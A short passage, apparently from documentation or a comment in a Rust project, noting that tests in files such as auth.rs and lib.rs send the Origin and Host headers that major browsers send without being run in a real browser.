  `auth.rs`, `lib.rs`). They send the `Origin` and `Host` headers that Chrome,
  Firefox and Safari send, but no real browser runs them.
